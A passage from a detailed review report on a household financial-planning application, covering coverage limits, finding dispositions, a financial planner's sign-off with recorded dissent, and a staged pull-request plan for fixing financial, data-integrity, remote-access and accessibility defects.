  - **Gateway and identity:** the panel did not inspect the gateway internals, the identity store or WebAuthn verification. The security pass then covered most of them (section 3, "Security pass" rows). Still not opened: `acl.py`, `key_acl.py`, `secret_box.py`, `ops.py`, `cli.py`, `src/remote_worker.py` in full, the gateway HTML/JS pages and the Admin app.
  - **Plan storage:** `plan_db_replace`, and the legacy and plan-data migrations.
  - **Build and calculation:** the build subprocess, Monte Carlo internals and cost, the withdrawal cascade, the Roth optimizer, state tax, AMT, QBI, NIIT, ACA credits, and the Illinois and New York estate functions.
  - **Imports and exports:** the security pass inspected `src/csv_exchange/*`, the broker activity parsers and the dashboard HTML export for security only. Still not inspected: 1099-B matching and wash sales, the Monarch Extractor's outbox, CSV round-trip fidelity, and the golden-master fixtures.
  - **Front end:** most per-step planner renderers, the Admin app's front end, and the gateway enrolment, account, sharing and viewer pages.
- **Unavailable evidence:**
  - Secret scanning of file contents was not available, because GitHub Advanced Security is not enabled. Only filenames were checked.
  - The list of collaborators could not be retrieved (403).
  - 22 relevant PRs were seen only as titles, and PR review comments were not collected.
  - Commit searches returned 30 of 246 matches.
- **Runtime and external limits:**
  - Windows socket behaviour across user accounts was not validated, nor were junction creation by worker accounts, DACLs and socket-owner lookup (security pass).
  - Excel was not run: whether a locally written workbook opens in Protected View, and whether WEBSERVICE or HYPERLINK fire without a prompt, decide how much R1214-SEC-09 matters.
  - The two-factor guessing rate in R1214-SEC-06 is a hand calculation from the throttle constants. A gateway restart resets the in-memory throttle, which would raise it.
  - 2027 reference values post-date the reviewers' knowledge.
  - No screen reader, automated accessibility checker or device was used.
  - Contrast ratios were computed from CSS values.
- **Documents:**
  - 32 of the 33 documents with an uncertain status remain uncertain.
  - The 281 archive exclusions were not rechecked.
  - DESIGN.md and OPERATIONS_RUNBOOK.md were read by section.
- **Data not read on purpose:** live household data (plan.rpx, app.db, identity.db, local_state/, saved_plans/, and the Monarch Extractor's untracked captures).
- **Findings not carried forward.** The architect's notes cite R1214-ARC-05 (cost of re-running attention checks) and the documentation expert's notes cite R1214-DOC-06 (stale DESIGN.md statements about stage implementations and a deleted admin shell). Neither was in the verified register passed to synthesis, and no verifier disposition is available. They are not reported as findings, and their areas keep their coverage status.

---

## 13. Finding disposition appendix

**Duplicates**

| Finding | Disposition | Duplicate of | Reason |
|---|---|---|---|
| R1214-QA-01 — Planner Monarch balance import accepts future-dated rows | duplicate (verified confirmed before merging) | R1214-ARC-01 | It describes the same defect: `import_balance_rows` has no future-date ceiling, and the fix for F-02 exists only in Financial Insight's `balance_store`. ARC-01 is kept because it covers more: it also covers renames that delete history and proposes the shared guard. QA-01's unique, verified evidence was merged into ARC-01: `auto_apply` can write $0 to small accounts set to "Always update" (`src/reconcile.py:39-40,218-222,662-671`); the upload route is REMOTE_OK (`src/server/monarch_routes.py:38-48`); and the regression test exists only on the Financial Insight side. Severity stays medium and confidence high. |

**Refuted, superseded or insufficient-evidence findings:** none. Every finding in the verified register was confirmed (28) or partially confirmed (10) before deduplication. R1214-FIN-09 (confirmed, low) was added at planner sign-off from a coverage-matrix note and re-verified from code. The register now holds 40 entries: 39 material findings and 1 duplicate. The security pass added 13 more material findings (R1214-SEC-01 to -13: 11 confirmed, 2 partially confirmed), so the report holds 52 material findings in all.

**Not carried forward:** R1214-ARC-05 and R1214-DOC-06 (section 12). No disposition is available.

**Material corrections made by verifiers** (kept on record because they change severity, confidence or scope)

- **R1214-FIN-01:** high/medium lowered to medium/low. The household shapes measured as at risk are very likely already flagged as having a base-plan shortfall. What remains is an evidence gap for households that are funded but at risk, not a demonstrated mislabel.
- **R1214-FIN-05:** lowered to low. It is a scope gap and a workaround was not ruled out.
- **R1214-FIN-08:** the size was understated. The overstatement is the $480K row difference per person ($960K for a couple), up to about $384K of tax at plan start, not one year of indexing. At planner sign-off (PL-01) this correction was carried into the finding's title, body and register entry. A timing window was also added: the defect is live only while the dataset holds a row dated after the current year.
- **Planner sign-off corrections** (section 14):
  - R1214-FIN-01: retitled as an evidence gap; the worked example marked hypothetical; the tolerance history corrected.
  - R1214-FIN-02: the affected population widened to survivor estates above one exclusion.
  - R1214-FIN-03: the start-age and switch assumption widened, and W4-10 added.
  - R1214-FIN-04: widened to the out-of-pocket fallback, and the gap corrected to $214.80 and about $430.
  - R1214-FIN-07: the fix changed to incremental pricing with netting.
  - R1214-FIN-09: added.
- **R1214-ARC-03:** the risk of another process getting to 5056/5057 first was already recorded as X-1 (SECURITY_MODEL.md:108). What is new is 5058 and hardening that differs from one call site to the next. The Windows socket behaviour is unverified.
- **R1214-ARC-08:** `_is_cash_symbol` is in use, not dead.
- **R1214-QA-02:** the route line citation was corrected to `attention_routes.py:18-37`. The front-end sub-claim is speculative.
- **R1214-QA-03:** this may be intended policy. It is now an owner decision (W0-05).
- **R1214-UX-03:** the claim that a focused button is destroyed applies mainly to screen-reader virtual-cursor users.
- **R1214-UX-11:** an invalid typed answer is never saved; only a hand-edited file shows the problem.
- **R1214-DOC-08 and R1214-DOC-10:** the framing was judged partly subjective.
- **Security pass corrections** (each security finding's own verifier):
  - **R1214-SEC-09:** partially confirmed and lowered from medium to low. The verifier corrected one citation and noted that the impact depends on how Excel treats a locally written workbook, which was not validated.
  - **R1214-SEC-12:** partially confirmed. The `broker_1099b/normalized.py:31` citation was dropped; the non-finite parsing in the other parsers stands.
  - **R1214-SEC-01:** the 64 MiB cap is at `host_guard.py:14`, not `:13`.
  - **R1214-SEC-02:** the fix depends on R1214-SEC-08, because otherwise a local caller can forge the source key.
  - **R1214-SEC-03** deepens **R1214-DOC-05**: DOC-05 recorded only the passkey set-up password check. SEC-03 adds change-password and recovery codes, and the passkey persistence path.
  - No security finding was refuted, judged a duplicate or left with insufficient evidence.

**Conflict records**

| | C1 | C2 | C3 | C4 |
|---|---|---|---|---|
| **Conflict** | R1214-ARC-02 says delete `attention_routes._skipped` as dead code. R1214-UX-01 needs tax items hidden from remote users. | R1214-UX-02 cites a 403 from the CSV-write switch as a way dismissals fail. R1214-ARC-02 shows the switch can never be off in production (`runtime_config.py:148`; orchestrator re-read). | R1214-ARC-01 recommends a shared guard module (a refactor). R1214-QA-01 treats the future-date ceiling as a correctness defect with no credible alternative. | R1214-FIN-04 wants a "Needs your action" flag for out-of-date Part B values. R1214-UX-01 hides tax items from remote users. |
| **Alternatives** | (a) delete `_skipped`; (b) keep its permission check; (c) replace it with a real server-side gate | (a) drop UX-02; (b) keep UX-02 on its other failure paths | (a) put the ceiling directly in the planner importer first; (b) ship it only through the shared module | (a) put the flag under the tax kind; (b) give it its own plan-assumption kind |
| **Decision criterion** | Functional correctness ranks above maintainability. | Accurate evidence; functional correctness. | Data integrity first, then maintainability. | Functional correctness: each user should see the flags for their own plan. |
| **Decision** | (c): replace it with an operator-session gate (W2-03 after W2-02). | (b): UX-02 stands because of failures from the network, the worker and 400 responses, and because focus loss is confirmed. Its Playwright check forces failure by intercepting the route. | W1-01 delivers the shared module and wires it into both importers in one change. The planner-side future ceiling is part of the exit criteria and must not be held back by the rename-hold work. If needed, the ceiling lands first and the rename hold follows in the same item. | (b): the Part B flag uses its own plan-scoped kind, so remote members see it (W2-06). |
| **Rationale** | Deleting without replacing leaves the remote dead end in place. Keeping a check on a permission everyone has changes nothing. | The silent-failure and focus defects are independent of the switch. | The ceiling is the data-integrity fix. The shared module stops the copies drifting apart again. | Part B is a household input stored in the plan, not an install-wide table. |
| **Consequence** | W2-03 depends on W0-01 and W2-02. | If W0-01 makes the switch real, the 403 path also becomes real and is already covered by W2-04. | The exit criteria for W1-01 put the ceiling first. | W2-06 depends on W2-05 and W1-06. |

**GitHub items and their final dispositions** (also in the last row of the coverage matrix)

- **Confirmed:** #595, #590, #579, #578, #495, #492, #391.
- **Resolved:** #594 (its browser-only dismissal gap was closed by #595; otherwise contextual only).
- **Contextual only:** #591, #589, #586, #562, #556, #524, #512.
- **Insufficient evidence:** #422, and the 20 further PRs seen only as titles.
- **Issues:** no open or flagged product issues exist.

---

## 14. Financial planner sign-off

### Verdict

**Approved with changes.** Some of the requested changes are material.

**What the planner reviewed.** The governance reference, the whole draft report, and the financial findings in the register. The planner also re-opened the source behind each financial claim:

- survivor benefits;
- the estate exemption and portability;
- the Medicare defaults;
- Financial Insight's tax on gains;
- the Charitable Giving and RMD Audit sheets;
- the Monte Carlo label.

**What the planner concluded.** All eight financial findings hold in substance. Jurisdiction and rule years are stated, and arithmetic defects are kept separate from suitability.

**What this sign-off is.** It is the financial-planner stage of this review. It does not replace the estate attorney, CPA or benefits review routed in W0-04, and those reviews are still open. It is also not the human planner sign-off that FINANCIAL_METHODS D8 requires before golden re-pins (W1-09, W4-07, W4-09, W4-10).

**How the changes were checked.** Each material change was re-verified against the code before it was applied. When applying them, the orchestrator also re-opened these locations:

- `src/planning_engines.py:2986-3006`;
- `src/parsing/client_sections.py:367,438-444`;
- `reference_src/schema.csv:322-327`;
- `src/reporting/sheets_stress.py:1399-1402,1465-1471,1500-1507`;
- `src/data_io.py:353-363,783,963-974,1003-1004`;
- `src/engine_kernels.py:1026-1031`;
- `src/tax_law.py:77-83`;
- `src/core.py:745-760,856-860,881-884,1532-1545`;
- `src/projection_stages/income.py:555-573`;
- `src/projection_stages/spending_and_rmd.py:676-712`;
- `src/realized_income_stack.py:1-14,118-128`;
- `src/projection_stages/gain_stacking.py:40-47`;
- `src/projection_stages/deterministic_engine.py:224-235,803-810,1199-1202`;
- `documentation/FINANCIAL_METHODS.md:92,127`;
- commit `e2809e75` (dated 2026-11-28).

### Requested changes and their resolution

| ID | Request | Material | Re-verification | Resolution |
|---|---|---|---|---|
| PL-01 | FIN-08: correct the size to the $480K row difference per person (about $384K of tax for a couple), retitle it, and add the yearly timing window | yes | upheld | Applied. New title. The body, impact, assumptions, implementation considerations and verification method are corrected, and three evidence rows are added. The executive summary, W1-04, V-F8, section 11 and section 13 are updated. Severity low and P2 are unchanged. Also applied: the verifier's refinement that a stored earlier `plan_start` can be affected outside the window, and that the test must pin the clock or use a fixture. |
| PL-02 | FIN-02: the affected population is survivor estates above one exclusion (about $15M combined), and a $25M pin is added | yes | upheld | Applied to the observed behavior, impact, verification method and verifier rationale, and to V-F2, W4-09, the tests to add and the executive summary. The pin is built with brk_inf = 0 and a first death before the terminal year. Severity medium is unchanged. |
| PL-03 | FIN-03: widen the start-age assumption (the locked reduction, and no switch from own benefit to survivor benefit), sign off the formula, and fix the re-pin dependency | yes | partially upheld | Applied: the widened assumption (finding, section 3, section 8, section 11, W0-04), and the re-pin dependency. W1-09 states that a second re-pin is accepted, and the new item W4-10 carries it. Not applied as stated: the relayed formula min(PIA × reduction, max(deceased's benefit, 82.5% of PIA)). It drops delayed credits when the deceased claimed after full retirement age, which breaks W1-03's own "no change at or after full retirement age" criterion. The conditional form is recorded in its place: the RIB-LIM ceiling applies only when the deceased's benefit is below PIA, and the base is max(PIA, actual benefit). W1-03 can proceed. |
| PL-04 | FIN-07: Option B can double count; price incrementally, including the Social Security and senior-deduction effects; strengthen V-F7; add an authority classification | yes | partially upheld | Applied: incremental pricing, the $90K/$50K case (about $6,165 today against $0), the torpedo and netting cases, and authority "secondary" with the rule status. Applied with a corrected reason: making Option B depend on the netting. Long-term gains are not inside the row's `taxable_inc`, so the risks are double counting seeded short-term gains and ignoring modelled gains in the 0% band. Updated: the options, recommendation, D9, section 8, W3-07 (effort now M) and V-F7. Severity low is unchanged. |
| PL-05 | FIN-04: add the out-of-pocket default mismatch (8000 against $10,000), record Part G $0 as an assumption, and use $214.80 and about $430 | yes | upheld | Applied to the title, evidence, impact, recommendation, assumptions and verification method. Also updated: section 3 (healthcare row), D4, section 8, W1-06, V-F4 and section 11. The out-of-pocket value is described as a cap on the wellness detail rows, not an expense. Severity medium is unchanged. |
| PL-06 | Record the RMD Audit single-start-age defect, and fold it into W1-07 with the QCD row | yes | upheld | Applied as the new low finding R1214-FIN-09, with a cross-reference in FIN-06. Also updated: section 3 (workbook row), W1-07 (now a reporting-layer RMD and QCD age sweep), V-F6, section 8, section 11 and section 13. The finding counts are now 39 (19 medium, 20 low). |
| PL-07 | FIN-01 wording: retitle it as an evidence gap, mark the example hypothetical, correct the tolerance history, add governance fields, and add the planner note on deterministic funding | no | not required | Applied in full. Severity medium, confidence low and W1-08 at P1 are unchanged. The stale "Confidence is medium" text in the assumptions is corrected to low. |
| PL-08 | Wording: the executive-summary claim about reference rows, the defect classes in section 11, and that section 14 does not replace professional review | no | not required | Applied in full: the executive-summary assessment, the section 4 defect grouping, the section 11 classification, this section and W0-04. |

No requested change was rejected outright. The parts of PL-03 and PL-04 that were not upheld are recorded as dissent below.

### Impact analysis of the material changes

- **PL-01 (FIN-08).**
  - What changed: the size, the title and the assumptions.
  - Recommendation and design: unchanged. Defaulting from the value at `plan_start` also fixes the missing-row understatement.
  - Urgency: higher. The defect is live until 31 December, and workbooks built from 2026-11-28 need a rebuild. Whether to flag them is an owner question in section 11.
  - Tests: they must pin the clock or `plan_start`. Otherwise they stop reproducing the defect on 2027-01-01.
  - Severity and priority: unchanged.
- **PL-02 (FIN-02).**
  - What changed: the affected population. It is now any survivor estate above one indexed exclusion, not only estates above $30M.
  - Why it matters: between about $15M and $30M the model shows a silent $0 where up to about $6M is due. That strengthens the case for shipping the W1-05 notice early.
  - Tests: one more pin ($25M).
  - Unchanged: recommendation, design, waves and severity.
- **PL-03 (FIN-03).**
  - Assumptions and scope: the start age and the switch were added and routed to W0-04.
  - Dependencies: W1-09 no longer implies a single re-pin. The new W4-10 (group T7) carries a second, conditional re-pin.
  - Tests: V-F3 adds a pin for a deceased who claimed at 70 (unchanged at full retirement age), and records the switch case as a known gap.
  - Formula: the design keeps the conditional RIB-LIM formula.
  - Severity: medium, unchanged. In the extended example, about $220 a month stays understated after the formula fix until W0-04 answers.
- **PL-04 (FIN-07).**
  - Recommendation: changed to incremental pricing, with Option B conditional on the netting.
  - Architecture: section 8 and the new D9.
  - Effort: W3-07 rises from S–M to M.
  - Tests: V-F7 gains a case that tells the results apart clearly, plus torpedo and netting cases.
  - Residual: the engine's own senior-deduction MAGI may leave out long-term gains. This is noted but not raised.
  - Severity: low, unchanged.
- **PL-05 (FIN-04).**
  - Scope: widened to the out-of-pocket fallback. It changes results only for blank-row plans whose wellness detail budget is above $8,000, so severity stays medium on the Part B gap.
  - Golden results: blank out-of-pocket fixtures may move in W1-09.
  - Assumptions: Part G $0 is recorded as unassessed.
- **PL-06 (FIN-09).**
  - Scope: a new low finding. It affects display only; projection figures are unaffected.
  - Waves: W1-07 widens without a change in effort.
  - Counts: the executive summary and section 13 counts are updated. No other wave, dependency or recommendation changes.

### Unresolved dissent

1. **FIN-01 (planner).**
   - The planner disagrees with the verifier that what remains is a narrow evidence gap.
   - Base-plan shortfall is flagged only when the deterministic projection, run at expected returns, has an unfunded gap (`src/engine_sections/monte_carlo_headline.py:936-945`). So plans that are funded but at risk, with roughly 60 to 90% Monte Carlo success, are probably the usual at-risk case, and they all carry the untested "within 8 points" label.
   - Severity medium and confidence low are accepted for the record. The issue stays unresolved until a paired-path run measures such a household (W1-08, W0-03).
2. **FIN-03, start age (planner).**
   - The start-at-60 and locked-reduction assumption may move survivor income more than the RIB-LIM formula fix does. That includes the missing strategy of taking one's own benefit first and the survivor benefit later.
   - It stays unresolved until the W0-04 benefits review answers it. Until then the results are understated in a conservative direction.
3. **FIN-02 and FIN-05 (planner).**
   - Two questions can only be settled by an estate attorney and a CPA (W0-04, W0-05):
     - whether the arithmetic is correct with portability off and a credit-shelter trust;
     - whether inherited IRAs are in scope, with the right RBD and eligible-designated-beneficiary rules.
   - Planner sign-off does not settle either.
4. **FIN-03, formula (re-verification against planner).**
   - The planner signed off min(PIA × survivor reduction, max(deceased's benefit, 82.5% of PIA)) unconditionally. Re-verification did not uphold that form, because it drops delayed credits when the deceased claimed after full retirement age.
   - The report records the conditional form instead.
   - The re-verification also held that a sign-off relayed through the workflow cannot close W0-04. The benefits counselor's answer is still required.
5. **FIN-07, reason for netting (re-verification against planner).**
   - The planner's stated reason was that the row's taxable income already includes the modelled realized gains. That holds only for short-term ledger gains.
   - The netting requirement is kept, with the corrected reason in PL-04 above.
6. **Status of this section (re-verification).**
   - The PL-03 re-verification advised keeping this section marked pending, because a workflow-relayed sign-off is not a recorded planner sign-off.
   - Resolution: this section records the planner stage's verdict, as this review's process requires. It does not count as the D8 sign-off for golden re-pins, or as a professional review. Both stay open (W0-04, W1-09, W4-10).

---

## 15. Implementation plan for the most important risks and opportunities

This plan covers the four risk categories and the opportunities in section 1. It adds no new work items. It takes every section 9 item that addresses a finding named there, plus W2-05, which W2-06 depends on, and puts them in order and into pull requests. Each item's full scope and exit criteria are in section 9, and its checks (V-…) are in section 10.

**Scope**

| Category | Findings | Items |
|---|---|---|
| 1. Imported balances can be corrupted | ARC-01 | W1-01, W1-02 |
| 2. Wrong figures and guidance | FIN-01 to FIN-04, FIN-06, FIN-08, FIN-09 | W0-03, W0-04, W1-03 to W1-09, W2-05, W2-06, W4-07, W4-09, W4-10 |
| 3. Remote use and its controls | DOC-01, ARC-02, ARC-03, UX-01, SEC-01 to -03, SEC-08 to -11, SEC-13 | W0-01, W1-10, W1-11, W1-13, W2-01 to W2-03, W2-11 to W2-14, W2-16 to W2-18 |
| 4. Accessibility | UX-02, UX-04, UX-05, UX-06 | W2-04, W3-01 to W3-03 |
| Opportunities: logic kept twice | ARC-01, DOC-11 | W1-01 (above), W4-06 |
| Opportunities: shims that always allow | ARC-02 | W0-01, W2-02 (above) |
| Opportunities: statuses nothing updates | DOC-04, DOC-05 | W1-12 |

**Not in this plan:** W0-02, W0-05, W1-14, W2-07 to W2-10, W2-15, W3-04 to W3-09, W4-01 to W4-05, W4-08 and W4-11. Their findings are not named in section 1's risks or opportunities. They include one reproducible data-integrity fix worth taking anyway: non-finite numbers in the broker parsers (W1-14, small).

**Order that matters**

- **W1-04 comes first because of the date.** Workbooks built before 2027-01-01 carry the overstated estate exemption (FIN-08).
- **One owner decision holds a long chain.** W0-01 → W2-02 → W2-03 → W2-04 → W3-03. The dead end for remote users (UX-01) is not fixed until it is made.
- **W1-09 depends on W1-03, W1-04, W1-06 and W1-08.**
- **Other chains:** W2-01 → W2-11; W2-12 → W2-13 → W2-14; W1-11 → W1-12 → W1-13 → W2-18; W3-01 → W3-02; W1-06 and W2-05 → W2-06.
- **Professional review:** W0-04 gates W4-09 and W4-10. W0-03 gates W4-07. W4-07, W4-09 and W4-10 share golden results, so they run one at a time.
- **Re-pins.** Section 9 sends every golden change through W1-09. If W1-04 alone moves a golden result, re-pin it in the same pull request with planner sign-off, so it can merge before 31 December and `main` stays passing. Keep W1-06, W1-03 and W1-09 on one branch.
- **W3-03.** Section 9 also orders it after W2-10 because they share front-end files. W2-10 is outside this plan, so W3-03 follows W2-04 directly.

**Usage levels** are relative to a 5-hour Pro-plan session: light, moderate or heavy. They are estimates, not token counts. Check `/usage` after each pull request and compare it with these levels.

### Stage 0 — Owner actions (no code; start now)

| Step | Action | Model, effort | Usage | Done when |
|---|---|---|---|---|
| W0-01 | Decide whether to remove the CSV-write switch or make it real | Opus, medium | light: reading this report | Decision recorded in DESIGN §3.3 and BACKLOG |
| W0-04 | Send the estate attorney, benefits counselor and CPA questions | none | none | Questions sent |

### Stage 1 — Before 31 December

| PR | Step | Change | Model, effort | Usage | What drives context | Done when |
|---|---|---|---|---|---|---|
| A | W1-04 | Take the blank estate exemption from the `plan_start` year on both parse paths | Sonnet, medium | light | `src/data_io.py` (1,124 lines; search, then read by range) | V-F8 |
| A | W1-05 | Show "portability is always assumed" at the input and in the workbook | Sonnet, medium | light | one input and the estate sheet | No output says portability is off without the notice |

After PR A merges, rebuild any workbook built from 2026-11-28 onward.

### Stage 2 — Data integrity and truthful statements

PRs B, C and D touch separate files and can run at the same time.

| PR | Step | Change | Model, effort | Usage | What drives context | Done when |
|---|---|---|---|---|---|---|
| B | W1-01 | One standard-library import guard for both stores: reject dates after tomorrow, hold partial renames | Opus, high | moderate | `reconcile.py` (785), `balance_store.py` (383), `monarch_repo.py` (258), `monarch_balances_import.py` (111) and their tests | V-A1 |
| B | W1-02 | Purge rows already dated in the future, with a warning, reachable in remote mode | Sonnet, medium | light to moderate | the same repo module, one route, one notice | A seeded 2099 row is cleaned and the next mirror succeeds |
| C | W1-10 | README remote-access, passkey, lost-phone and Monarch-host text | Sonnet, medium | light | `README.md` (238) and the runbook section | V-D1 |
| C | W1-11 | Correct DESIGN, CONTRIBUTING and SECURITY_MODEL | Sonnet, medium | light to moderate | `DESIGN.md` (2,334; read by section) | Searches find none of the stale claims |
| C | W1-12 | Archive shipped plans, record deferrals, add a check for stale statuses | Sonnet, medium | light to moderate | `future/`, BACKLOG, the index generator | V-D4 |
| C | W1-13 | Record that Financial Insight lockout is per account, backups carry sealed tokens, and plan links write as the gateway | Sonnet, medium | light | `SECURITY_MODEL.md` (180) and three cited code ranges | No row credits a control the code lacks |
| D | W1-08 | Stop the "within 8 points" label under about 95%, with a funded-but-at-risk test shape | Opus, high | moderate | test runs to find the shape | V-F1 |

PR C is docs-only apart from the W1-12 check. Split that check into its own pull request if the docs should merge without waiting for CI.

### Stage 3 — Remaining financial correctness

PRs E and F are independent.

| PR | Step | Change | Model, effort | Usage | What drives context | Done when |
|---|---|---|---|---|---|---|
| E | W1-07 | Generate the Charitable Giving text from the engine and use each member's RMD age | Sonnet, medium | light | a search of `src/reporting`; do not read every sheet builder | V-F6 |
| F | W1-06 | Part B from the dated row; Part D and out-of-pocket fallbacks match the schema | Sonnet, high | light to moderate | `data_io.py`, the reference rows | V-F4 |
| F | W1-03 | Survivor benefit: apply the RIB-LIM ceiling only when the deceased's benefit is below PIA | Opus, high | moderate | `income.py` (668), `social_security_factors.py` (107), hand-computed pins | V-F3 |
| F | W1-09 | Re-pin golden results in order and record planner sign-off | Opus, high | **heavy** | repeated test-and-fix cycles | Every golden change is explained by one of the fixes |

### Stage 4 — Remote and export hardening

PRs G, H and I can run at the same time. PR J follows PR C.

| PR | Step | Change | Model, effort | Usage | What drives context | Done when |
|---|---|---|---|---|---|---|
| G | W2-01 | Exclusive port binding, a check of who is listening before handing over the token, startup error on a busy 5058 | Opus, high | moderate | `server.py` (99), `main.py` (606), token gate, Admin launcher | V-A3, plus a manual check on the multi-user host |
| G | W2-11 | Serve 5058 with the gateway's deadlines, connection cap and body limits | Opus, high | moderate | `gateway/server.py` (549), `http_runtime/server.py` | V-S1 |
| H | W2-12 | Trust the forwarded address only from the Tailscale peer | Opus, high | moderate | both listeners and `winapi` | V-S2 |
| H | W2-13 | Per-source lockout in the identity store | Opus, high | moderate | `identity/store.py` (747), `access_routes.py` (596) | V-S2 |
| H | W2-14 | Limit password re-checks and require a second factor to add a passkey | Opus, high | moderate | the same two files | V-S3 |
| I | W2-16 | Force imported text to stay text in workbook and CSV exports | Sonnet, high | moderate | `workbook_common.py` (1,252), `csv_exchange/` | V-S5; CSV round trips unchanged |
| I | W2-17 | Escape the offline HTML dashboard | Sonnet, medium | light | `dashboard.py` (582) | V-S5 |
| J | W2-18 | Strip connector tokens from gateway backups, or keep and document them (owner chooses) | Sonnet, high | light to moderate | `backup_store.py`, restore path | Backups match SECURITY_MODEL |

### Stage 5 — Needs-your-action list and accessibility

PRs K and L wait for W0-01. PR M does not and can start at any time.

| PR | Step | Change | Model, effort | Usage | What drives context | Done when |
|---|---|---|---|---|---|---|
| K | W2-02 | Remove the CSV-write switch or make it real, per W0-01 | Opus, high | **heavy** | about 45 handlers and the route manifest | Contract test and regenerated manifest |
| L | W2-03 | Gate tax items on the server for operator sessions; message when the Admin app is unreachable | Sonnet, high | moderate | `attention.py`, one front-end module | V-U1 |
| L | W2-04 | Show failed dismissals and keep focus in the list | Sonnet, medium | light to moderate | the same front-end module | V-U2 |
| L | W2-05 | Parse attention timestamps as datetimes, with tests | Sonnet, medium | light to moderate | `attention.py` and its tests | Lines 102-108 are covered |
| L | W2-06 | Flag a Part B value below the current row (after PR F) | Sonnet, medium | light | one attention provider | Remote members see the flag for their own plan |
| M | W3-01 | Financial Insight account picker as a native dialog | Sonnet, high | moderate | Financial Insight `index.html` (large inline script; read by range) | V-U4 |
| M | W3-02 | Financial Insight colours from tokens, with a limit test | Sonnet, medium | light | the same file | V-U5 |
| N | W3-03 | Nav status words, screen-reader badge text and heading (after PR L) | Sonnet, high | moderate | label-fit checks at three widths | V-U6 |
| O | W4-06 | One source for the Draw Forecast limitation text | Sonnet, medium | light | `draw_forecast.py` and its payload script | No second copy of the text; a flat-growth plan shows the right notice |

PR O is independent of everything else.

### Stage 6 — Work that waits on an answer

| PR | Step | Waits for | Change | Model, effort | Usage | Done when |
|---|---|---|---|---|---|---|
| (none) | W0-03 | W1-08 | Choose the Monte Carlo fix | Opus, high | light | Decision recorded |
| P | W4-07 | W0-03, W1-09 | Apply the chosen fix, rerun the study, re-pin | Opus, high | **heavy** | V-F1 |
| Q | W4-09 | W0-04, W1-05 | Portability arithmetic as signed off | Opus, high | moderate | V-F2 |
| R | W4-10 | W0-04, only if the answer changes the assumption | Survivor start age and benefit switch | Opus, high | moderate | V-F3, switch case |

### Expensive steps and how to narrow them

| Step | Why it is expensive | How to narrow it |
|---|---|---|
| W1-09 | Repeated golden test cycles | Re-pin one change at a time; run only the golden-master tier first; log output to a file |
| W2-02 | About 45 handlers and the route manifest | Work from a search list, one route module per commit |
| W4-07 | Repeated study runs and golden cycles | Measure only the pressure shapes before the full tier |

Give each heavy step its own session, started with a fresh quota.
